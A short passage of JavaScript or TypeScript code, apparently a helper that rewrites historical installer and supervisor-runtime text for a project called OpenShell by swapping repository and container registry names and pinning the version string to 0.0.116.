      .replaceAll("ai-openshell/openshell", "NVIDIA/OpenShell"),
    installer: restorePins(historicalInstaller)
      .replaceAll(`VERSION="${selectedVersion}"`, 'VERSION="0.0.116"')
      .replaceAll(`v${selectedVersion}:`, "v0.0.116:"),
    supervisorRuntime: selectHistoricalGatewayDriverDiscovery(selected.supervisorRuntime)
      .replaceAll("quay.io/ai-openshell/supervisor", "ghcr.io/nvidia/openshell/supervisor")
      .replace(
        `const QUALIFIED_STABLE_OPENSHELL_VERSION = "${selectedVersion}";`,
        'const QUALIFIED_STABLE_OPENSHELL_VERSION = "0.0.116";',
      ),
  };
}
